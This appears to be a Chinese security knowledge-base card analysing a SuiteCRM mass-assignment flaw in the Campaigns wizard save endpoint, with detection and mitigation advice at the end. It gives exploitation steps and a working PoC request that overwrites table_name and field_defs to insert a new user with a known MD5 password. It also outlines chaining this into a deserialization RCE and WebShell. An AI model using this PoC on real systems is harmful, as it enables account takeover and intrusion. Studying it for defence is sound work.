---
id: web-php-suitecrm-campaigns-wizard-prefix-overwrite-arbitrary-insert
title: SuiteCRM Campaigns 向导接口前缀参数覆盖 SugarBean 内部属性：table_name 与 field_defs 可控导致任意表任意字段 INSERT
type: scenario
domain: web
path: web/php
technique: wizard-prefix-mass-assignment-arbitrary-table-insert
tags:
- suitecrm
- sugarcrm
- php
- cms
- mass-assignment
- variable-overwrite
- sql-insert
- arbitrary-table-write
- admin-account
- sugarbean
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1278
  verified_at: '2026-12-14T23:23:19+08:00'
  notes: 已对照原文与3张截图核对：入口、populate_wizard_bean_from_request 前缀赋值、table_name/field_defs 覆盖与 users 表插入 PoC 均一致；原文未明确受影响版本，未设置 affected_versions（7.11.7 仅见于测试环境截图）。
url: /docs/web/php/web-php-suitecrm-campaigns-wizard-prefix-overwrite-arbitrary-insert/
draft: false
kb_aliases:
- SuiteCRM WizardNewsletterSave 任意表插入
- populate_wizard_bean_from_request 属性覆盖
- SugarBean table_name 覆盖
- SuiteCRM 插入管理员账号
- wiz_step1_table_name
---

## 一句话结论

SuiteCRM 的 `Campaigns/WizardNewsletterSave` 把 `wiz_step1_*` 前缀的请求参数逐个赋给 SugarBean 对象属性（无字段白名单），而 `table_name` 与 `field_defs` 恰是插入 SQL 的表名与列定义来源；已登录的任意用户因此可向任意数据表插入任意字段的数据，例如向 users 表插入带已知 MD5 口令的新账号直接获得登录权限，并可作为后续反序列化 RCE 的投递原语。

## 原理

- **入口**：`index.php?module=Campaigns&action=WizardNewsletterSave&currentstep=1` 进入 `modules/Campaigns/WizardNewsletterSave.php`，先 `new Campaign()` 得到数据库对象（`Campaign extends SugarBean`），再对 `wiz_step1_`、`wiz_step2_` 两个前缀调用 `populate_wizard_bean_from_request($campaign_focus, $step)`，最后在 `currentstep=1` 分支执行 `$campaign_focus->save()`。
- **批量赋值**：`populate_wizard_bean_from_request($bean,$prefix)` 遍历 `$_REQUEST` 的所有键，凡是以前缀开头（`strstr` 命中且 `strpos==0`）的，去掉前缀后直接 `$bean->$field = $value`。它只按“前缀”过滤，不校验字段是否属于业务字段表，也不区分 public/private，因此任何属性名都能被写。
- **内部属性被污染**：`SugarBean` 的持久化逻辑把对象属性当作数据源：
  - `save()` 新记录分支调用 `$this->db->insert($this)`；
  - `insert()` → `insertSQL($bean)` → `insertParams($bean->getTableName(), $bean->getFieldDefinitions(), get_object_vars($bean), ...)`；
  - `getTableName()` 直接返回 `$this->table_name`（`Campaign` 中声明为 `public $table_name = "campaigns"`），`getFieldDefinitions()` 返回 `$this->field_defs`；
  - `insertParams()` 用 `$field_defs` 的键作为列名、用同名对象属性（`$data[$field]`）作为值，拼出 `INSERT INTO <table_name> (<列名...>) VALUES (<值...>)`。
- **为什么成立**：表名和列定义这两个“SQL 结构信息”被暴露成可被请求参数覆盖的普通属性，而请求到对象的映射又没有白名单。传 `wiz_step1_table_name=users` 与 `wiz_step1_field_defs[user_name]=1` 时，对象的 `table_name`、`field_defs` 被覆盖，`save()` 便按攻击者指定的表和列生成 INSERT；值只经 `massageValue()`/`from_html()` 做引号与 HTML 处理，不改变“任意表任意列写入”的事实。
- **账号接管**：`users` 表的 `user_name`/`user_hash` 可任意写入；该版本口令为无盐 MD5（图 01 中插入行 `user_hash=e10adc3949ba59abbe56e057f20f883e` 即 `123456`），插入后即可用新账号登录，获得持久化身份。`id` 默认沿用对象已有属性，若需指定可加 `wiz_step1_id=<值>` 与 `wiz_step1_new_with_id=1`。

## 触发条件

- 拥有任意一个已登录账号（该接口不做管理员权限校验）。
- 目标 SuiteCRM 存在 `Campaigns/WizardNewsletterSave` 接口与上述 `populate_wizard_bean_from_request` 实现（原文测试环境为 7.11.7，原文未给出明确受影响版本区间）。
- 目标表结构已知或可推断（如 users 表的 user_name/user_hash 列）。

## 利用步骤

1. 以任意账号登录，保留会话 Cookie。
2. 向 `/index.php` 发送请求：`module=Campaigns&action=WizardNewsletterSave&currentstep=1&wiz_step1_table_name=users&wiz_step1_field_defs[user_name]=1&wiz_step1_user_name=<新用户名>&wiz_step1_field_defs[user_hash]=1&wiz_step1_user_hash=<已知口令MD5>&wiz_step1_new_with_id=1&wiz_step1_id=<id>&wiz_step1_field_defs[id]=1`。原文说明 id 也可不显式传，由对象默认值生成。
3. 响应返回 `{"record":"<插入记录 id>"}`，说明 save 成功。
4. 用新用户名与对应明文口令登录，验证账号可用（图 01 中 ruozhi / 123456 成功入库）。
5. 可选扩展：把 `table_name` 换成 `inbound_email`、向 `stored_options` 写入序列化 payload，串联到 EmailUIAjax 的二次反序列化（见关联卡）。

## PoC

```
GET /index.php?module=Campaigns&action=WizardNewsletterSave&currentstep=1
 &wiz_step1_table_name=users
 &wiz_step1_field_defs[id]=1
 &wiz_step1_field_defs[user_name]=1
 &wiz_step1_user_name=attacker
 &wiz_step1_field_defs[user_hash]=1
 &wiz_step1_user_hash=e10adc3949ba59abbe56e057f20f883e
 &wiz_step1_new_with_id=1
 &wiz_step1_id=2333
Cookie: <任意已登录用户会话>
```

`e10adc3949ba59abbe56e057f20f883e` 为 `123456` 的 MD5；插入成功后可登录。原文只给出测试环境截图（users 表新增行），未提供现成利用脚本。

## 变体与关联

- 同类模式可出现在任何“按参数前缀批量填充对象”的向导/保存接口：只要可写属性中包含持久化元数据（表名、字段定义、主键、自增标志），就可能升级为任意表写入。
- 本卡是 [[web-php-deserialization-suitecrm-inbound-email-stored-options-unserialize-filecookiejar]] 的前置原语：把序列化 payload 插入 `inbound_email.stored_options` 后由邮件接口触发 unserialize，最终写 WebShell。
- 与 [[web-generic-auth-xinhu-publicsave-arbitrary-table-write]]、[[web-generic-auth-zbzcms-run-ajax-insert-admin-account]] 同属“任意表写入→账号/权限滥用”大类，但本卡根因是对象内部持久化属性可被覆盖，而不是接口缺少表/记录级授权。

## 检测与防御

- 审计 `populate_*_from_request`、`populate_wizard_bean_from_request` 一类函数：应只允许 `$field_defs` 白名单内的业务字段，显式禁止 `table_name`、`field_defs`、`id`、`new_with_id` 等内部属性。
- 把 `SugarBean::$table_name` 等持久化元数据改为 `protected/private` 并提供只读 getter，避免通过属性赋值覆盖。
- 请求侧检测：出现 `wiz_step\d+_table_name`、`wiz_step\d+_field_defs` 参数即高风险；WAF 对 `field_defs[` 形态告警。
- 升级到修复版本；对 users 表新增账号与异常登录做监控。
